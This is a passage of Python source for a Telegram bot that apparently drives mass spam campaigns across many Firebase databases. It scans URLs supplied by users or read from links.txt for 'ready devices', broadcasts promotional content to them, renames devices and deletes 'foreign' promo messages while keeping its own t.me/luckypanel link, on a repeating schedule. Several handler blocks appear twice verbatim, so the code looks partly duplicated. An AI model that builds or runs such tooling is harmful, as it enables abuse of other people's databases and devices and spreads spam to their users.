        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        if cfg.get("enabled"):
            _sched_runtime["next_run"] = time.time() + hrs * 3600
        safe_answer_cb(call.id, f"⏱ Interval set to Every {int(hrs)}h")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_int_custom":
        safe_answer_cb(call.id)
        _set(cid, _new_state(action="sched", step="SCHED_CUSTOM_HOURS"))
        edit_telegram_message(
            cid, mid,
            "⏱ <b>CUSTOM SCHEDULER INTERVAL</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Send the interval in <b>hours</b> (e.g., <code>1</code>, <code>4</code>, <code>6</code>, <code>12</code>, <code>24</code>):",
            reply_markup=back_keyboard()
        )
        return

    if data == "sched_set_pattern":
        safe_answer_cb(call.id)
        _set(cid, _new_state(action="sched", step="SCHED_SET_PATTERN"))
        cfg = _load_sched_cfg()
        cur = cfg.get("delete_pattern", "").strip()
        cur_txt = f"\nCurrent: <code>{html.escape(cur[:50])}</code>" if cur else "\nCurrent: <i>None</i>"
        edit_telegram_message(
            cid, mid,
            f"🗑️ <b>PRE-ASSIGN AUTO-DELETE PATTERNS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━{cur_txt}\n\n"
            f"Send <b>1 or more</b> text / URL / phrases (<b>one per line</b>) to automatically delete after every scheduled run:",
            reply_markup=back_keyboard()
        )
        return

    if data == "sched_clear_pattern":
        cfg = _load_sched_cfg()
        cfg["delete_pattern"] = ""
        _save_sched_cfg(cfg)
        safe_answer_cb(call.id, "🧹 Delete pattern cleared (will skip delete).")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_status":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        enabled = cfg.get("enabled", False)
        is_run = _is_sched_running()
        next_in = ""
        if enabled and not is_run and _sched_runtime["next_run"] > time.time():
            rem = int(_sched_runtime["next_run"] - time.time())
            next_in = f"\n⏳ <b>Next Run In:</b> <code>{rem // 3600}h {(rem % 3600) // 60}m {rem % 60}s</code>"
        elif enabled and is_run:
            elapsed = int(time.time() - _sched_runtime["started_at"])
            next_in = f"\n⏱ <b>Elapsed:</b> <code>{elapsed}s</code>"

        last_logs = cfg.get("logs", [])
        last_line = f"\n🕒 <b>Last Run:</b> {last_logs[0]['ts']} — <b>{last_logs[0]['status']}</b>" if last_logs else "\n🕒 <b>Last Run:</b> <i>Never</i>"

        st_txt = (
            f"📊 <b>SCHEDULER LIVE STATUS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📡 <b>Schedule Enabled:</b> {'🟢 YES' if enabled else '🔴 NO'}\n"
            f"⚙️ <b>Job Running Now:</b> {'⚡ YES' if is_run else '⚪ IDLE'}\n"
            f"📍 <b>Current Stage:</b> <code>{_sched_runtime['stage']}</code>\n"
            f"📈 <b>Stage Progress:</b> <code>{_sched_runtime['progress'] or 'N/A'}</code>"
            f"{next_in}"
            f"{last_line}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        edit_telegram_message(cid, mid, st_txt, reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_logs":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        logs = cfg.get("logs", [])[:5]
        if not logs:
            log_txt = "📜 <b>SCHEDULER LOGS (LAST 5)</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n<i>No automation runs recorded yet.</i>"
        else:
            blocks = []
            for idx, lg in enumerate(logs, 1):
                del_line = "deleted - skipped" if lg.get("delete_skipped") else f"deleted - {lg.get('deleted', 0):,} messages"
                blocks.append(
                    f"<b>#{idx} [{lg.get('ts', '')}]</b>\n"
                    f"<code>{del_line}</code>\n"
                    f"Scan ({lg.get('devices', 0):,}) → Blast+Rename ({lg.get('updated', 0):,}) → Delete → <b>{lg.get('status', 'JOB SUCCESS')}</b>"
                )
            log_txt = "📜 <b>SCHEDULER LOGS (LAST 5)</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n" + "\n\n".join(blocks)
        edit_telegram_message(cid, mid, log_txt, reply_markup=scheduler_menu_keyboard(cfg))
        return

    # ── SCHEDULER: Menu & Automation Controls ──
    if data == "sched_menu":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        if not cfg.get("owner_cid"):
            cfg["owner_cid"] = cid
            _save_sched_cfg(cfg)
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_start":
        cfg = _load_sched_cfg()
        cfg["enabled"] = True
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        hrs = float(cfg.get("interval_hours", 1.0))
        _sched_runtime["next_run"] = time.time() + hrs * 3600
        safe_answer_cb(call.id, f"▶️ Scheduler Started (Every {hrs}h)")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_stop":
        cfg = _load_sched_cfg()
        cfg["enabled"] = False
        _save_sched_cfg(cfg)
        if _is_sched_running():
            _sched_runtime["stop"] = True
        _sched_runtime["next_run"] = 0.0
        safe_answer_cb(call.id, "⏹️ Scheduler Stopped")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_run_now":
        if _is_sched_running():
            safe_answer_cb(call.id, f"⚠️ Already running: {_sched_runtime['stage']}", show_alert=True)
            return
        if _active_count() >= MAX_CONCURRENT_JOBS:
            safe_answer_cb(call.id, "⚠️ A manual job is currently active. Wait for it to finish.", show_alert=True)
            return
        cfg = _load_sched_cfg()
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        safe_answer_cb(call.id, "⚡ Launching Scheduler Job now...")
        threading.Thread(target=_run_scheduler_job, args=(cid,), daemon=True).start()
        edit_telegram_message(
            cid, mid,
            "⚡ <b>SCHEDULER JOB LAUNCHED!</b>\n"
            "Running: Scan → Broadcast + Device Change → Auto Match &amp; Delete.\n"
            "Tap <b>📊 Live Status</b> anytime to track progress.",
            reply_markup=scheduler_menu_keyboard(cfg)
        )
        return

    if data in ("sched_int_1", "sched_int_2", "sched_int_3"):
        hrs = float(data.split("_")[-1])
        cfg = _load_sched_cfg()
        cfg["interval_hours"] = hrs
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        if cfg.get("enabled"):
            _sched_runtime["next_run"] = time.time() + hrs * 3600
        safe_answer_cb(call.id, f"⏱ Interval set to Every {int(hrs)}h")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_int_custom":
        safe_answer_cb(call.id)
        _set(cid, _new_state(action="sched", step="SCHED_CUSTOM_HOURS"))
        edit_telegram_message(
            cid, mid,
            "⏱ <b>CUSTOM SCHEDULER INTERVAL</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Send the interval in <b>hours</b> (e.g., <code>1</code>, <code>4</code>, <code>6</code>, <code>12</code>, <code>24</code>):",
            reply_markup=back_keyboard()
        )
        return

    if data == "sched_set_pattern":
        safe_answer_cb(call.id)
        _set(cid, _new_state(action="sched", step="SCHED_SET_PATTERN"))
        cfg = _load_sched_cfg()
        cur = cfg.get("delete_pattern", "").strip()
        cur_txt = f"\nCurrent: <code>{html.escape(cur[:50])}</code>" if cur else "\nCurrent: <i>None</i>"
        edit_telegram_message(
            cid, mid,
            f"🗑️ <b>PRE-ASSIGN AUTO-DELETE PATTERNS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━{cur_txt}\n\n"
            f"Send <b>1 or more</b> text / URL / phrases (<b>one per line</b>) to automatically delete after every scheduled run:",
            reply_markup=back_keyboard()
        )
        return

    if data == "sched_clear_pattern":
        cfg = _load_sched_cfg()
        cfg["delete_pattern"] = ""
        _save_sched_cfg(cfg)
        safe_answer_cb(call.id, "🧹 Delete pattern cleared (will skip delete).")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_status":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        enabled = cfg.get("enabled", False)
        is_run = _is_sched_running()
        next_in = ""
        if enabled and not is_run and _sched_runtime["next_run"] > time.time():
            rem = int(_sched_runtime["next_run"] - time.time())
            next_in = f"\n⏳ <b>Next Run In:</b> <code>{rem // 3600}h {(rem % 3600) // 60}m {rem % 60}s</code>"
        elif enabled and is_run:
            elapsed = int(time.time() - _sched_runtime["started_at"])
            next_in = f"\n⏱ <b>Elapsed:</b> <code>{elapsed}s</code>"

        last_logs = cfg.get("logs", [])
        last_line = f"\n🕒 <b>Last Run:</b> {last_logs[0]['ts']} — <b>{last_logs[0]['status']}</b>" if last_logs else "\n🕒 <b>Last Run:</b> <i>Never</i>"

        st_txt = (
            f"📊 <b>SCHEDULER LIVE STATUS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📡 <b>Schedule Enabled:</b> {'🟢 YES' if enabled else '🔴 NO'}\n"
            f"⚙️ <b>Job Running Now:</b> {'⚡ YES' if is_run else '⚪ IDLE'}\n"
            f"📍 <b>Current Stage:</b> <code>{_sched_runtime['stage']}</code>\n"
            f"📈 <b>Stage Progress:</b> <code>{_sched_runtime['progress'] or 'N/A'}</code>"
            f"{next_in}"
            f"{last_line}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        edit_telegram_message(cid, mid, st_txt, reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_logs":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        logs = cfg.get("logs", [])[:5]
        if not logs:
            log_txt = "📜 <b>SCHEDULER LOGS (LAST 5)</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n<i>No automation runs recorded yet.</i>"
        else:
            blocks = []
            for idx, lg in enumerate(logs, 1):
                del_line = "deleted - skipped" if lg.get("delete_skipped") else f"deleted - {lg.get('deleted', 0):,} messages"
                blocks.append(
                    f"<b>#{idx} [{lg.get('ts', '')}]</b>\n"
                    f"<code>{del_line}</code>\n"
                    f"Scan ({lg.get('devices', 0):,}) → Blast+Rename ({lg.get('updated', 0):,}) → Delete → <b>{lg.get('status', 'JOB SUCCESS')}</b>"
                )
            log_txt = "📜 <b>SCHEDULER LOGS (LAST 5)</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n" + "\n\n".join(blocks)
        edit_telegram_message(cid, mid, log_txt, reply_markup=scheduler_menu_keyboard(cfg))
        return

    # ── DEVICE CHANGE: Main Submenu (Server links.txt or Custom URLs) ──
    if data == "mode_rename":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            safe_answer_cb(call.id, "⚠️ A task is currently running!")
            return

        safe_answer_cb(call.id)
        edit_telegram_message(
            cid, mid,
            "🏷️ <b>DEVICE CHANGE</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Update device names across target databases.\n\n"
            "<b>Select target database source:</b>",
            reply_markup=rename_source_keyboard()
        )
        return

    if data == "rename_from_server":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if _active_count() >= MAX_CONCURRENT_JOBS:
            safe_answer_cb(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.", show_alert=True)
            return

        urls = read_server_links()
        if not urls:
            safe_answer_cb(call.id, "❌ links.txt is empty or missing.", show_alert=True)
            return

        safe_answer_cb(call.id, "Scanning server links...")
        _set(cid, _new_state(urls=urls, mode="default", action="rename", step="SCANNING", active=True))

        edit_telegram_message(
            cid, mid,
            f"🔍 <b>Initiating Pre-Scan across {len(urls)} Server URLs...</b>\n"
            f"<i>Connecting to databases to tally ready devices for Device Change...</i>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_scan_thread, args=(cid, mid, urls), daemon=True).start()
        return

    if data == "rename_from_custom":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return

        _set(cid, _new_state(urls=[], mode="custom", action="rename", step="CUSTOM_LINKS", prompt_mid=mid))
        safe_answer_cb(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (DEVICE CHANGE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done &amp; Scan Devices</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── BROADCAST: Mode Server Default ──
    if data == "mode_default":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            bot.answer_callback_query(call.id, "⚠️ A task is currently running!")
            return

        urls = read_server_links()
        if not urls:
            bot.answer_callback_query(call.id, "❌ links.txt is empty or missing.")
            return

        bot.answer_callback_query(call.id, "Scanning server links...")
        _set(cid, _new_state(urls=urls, mode="default", action="broadcast", step="SCANNING"))

        edit_telegram_message(
            cid, mid,
            f"🔍 <b>Initiating Pre-Scan across {len(urls)} Server URLs...</b>\n"
            f"<i>Connecting to databases to tally ready devices...</i>"
        )
        threading.Thread(target=_scan_thread, args=(cid, mid, urls), daemon=True).start()
        return

    # ── BROADCAST: Mode Custom Links ──
    if data == "mode_custom":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            bot.answer_callback_query(call.id, "⚠️ A task is currently running!")
            return

        _set(cid, _new_state(urls=[], mode="custom", action="broadcast", step="CUSTOM_LINKS", prompt_mid=mid))
        bot.answer_callback_query(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (BROADCAST)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done & Scan</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── MATCH & DELETE: Main Submenu ──
    if data == "mode_delete_menu":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            bot.answer_callback_query(call.id, "⚠️ A task is currently running!")
            return

        bot.answer_callback_query(call.id)
        del_menu_txt = (
            f"🗑️ <b>MATCH & DELETE CLEANER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Clean & remove unwanted messages from devices.\n\n"
            f"<b>Select target databases to scan:</b>"
        )
        edit_telegram_message(cid, mid, del_menu_txt, reply_markup=delete_source_keyboard())
        return

    # ── MATCH & DELETE: From Server links.txt (Direct Start) ──
    if data == "del_from_server":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        urls = read_server_links()
        if not urls:
            safe_answer_cb(call.id, "❌ links.txt is empty or missing.")
            return

        _set(cid, _new_state(urls=urls, mode="default", action="delete", step="RUNNING", active=True))
        safe_answer_cb(call.id, "🗑️ Starting Auto-Delete...")
        edit_telegram_message(
            cid, mid,
            f"🗑️ <b>STARTING AUTO-CLEAN ACROSS {len(urls):,} DATABASES...</b>\n"
            f"<i>Purging all foreign top/promo spam inline (keeping t.me/luckypanel)...</i>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_direct_auto_delete_thread, args=(cid, mid, urls), daemon=True).start()
        return

    # ── MATCH & DELETE: From Custom URLs ──
    if data == "del_from_custom":
        _set(cid, _new_state(urls=[], mode="custom", action="delete", step="DEL_CUSTOM_LINKS", prompt_mid=mid))
        bot.answer_callback_query(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (DELETE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done & Next</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── Custom Links Done ──
    if data == "custom_done":
        if not job or not job.get("urls"):
            bot.answer_callback_query(call.id, "⚠️ You haven't added any URLs yet!")
            return

        urls = job["urls"]
        if job.get("action") == "delete":
            job["step"] = "RUNNING"
            job["active"] = True
            job["stop"] = False
            safe_answer_cb(call.id, "🗑️ Starting Auto-Delete...")
            edit_telegram_message(
                cid, mid,
                f"🗑️ <b>STARTING AUTO-CLEAN ACROSS {len(urls):,} CUSTOM DATABASES...</b>\n"
                f"<i>Purging all foreign top/promo spam inline (keeping t.me/luckypanel)...</i>",
                reply_markup=stop_keyboard()
            )
            threading.Thread(target=_direct_auto_delete_thread, args=(cid, mid, urls), daemon=True).start()
            return
        else:
            job["step"] = "SCANNING"
            bot.answer_callback_query(call.id, "Scanning custom links...")
            edit_telegram_message(
                cid, mid,
                f"🔍 <b>Initiating Pre-Scan across {len(urls)} Custom URLs...</b>\n"
                f"<i>Connecting to databases to tally ready devices...</i>"
            )
            threading.Thread(target=_scan_thread, args=(cid, mid, urls), daemon=True).start()
            return

    # ── Launch Broadcast ──
    if data == "start_job":
        if _active_count() >= MAX_CONCURRENT_JOBS:
            bot.answer_callback_query(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.")
            return

        if not job or not job.get("targets"):
            bot.answer_callback_query(call.id, "Session expired. Tap /start.")
            return

        bot.answer_callback_query(call.id, "Launching Broadcast...")
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        edit_telegram_message(cid, mid, "⚡ <b>Engaging high-speed async broadcast pipelines...</b>")
        threading.Thread(target=_broadcast_thread, args=(cid, job), daemon=True).start()
        return

    # ── Launch Delete ──
    if data == "start_delete_job":
        if _active_count() >= MAX_CONCURRENT_JOBS:
            bot.answer_callback_query(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.")
            return

        if not job or not job.get("targets"):
            bot.answer_callback_query(call.id, "Session expired. Tap /start.")
            return

        bot.answer_callback_query(call.id, "Starting Deletion...")
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        edit_telegram_message(cid, mid, "🗑️ <b>Engaging high-speed deletion pipelines...</b>")
        threading.Thread(target=_delete_thread, args=(cid, job), daemon=True).start()
        return

    bot.answer_callback_query(call.id)

# ── Polling Guardian ────────────────────────────────────────────────────────
if __name__ == "__main__":
    print("🤖 Broadcast & Cleaner Bot Online...")
    threading.Thread(target=_scheduler_daemon, daemon=True).start()
    # Small initial backoff to allow old Railway deploy container to finish terminating
    time.sleep(2)
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=20)
        except Exception as e:
            err_str = str(e).lower()
            if "409" in err_str or "conflict" in err_str:
                print(f"[409 Conflict] Another instance is active. Retrying in 12s...")
                time.sleep(12)
            else:
                print(f"[Guardian Restart] {e} — restarting polling in 4s...")
                time.sleep(4)
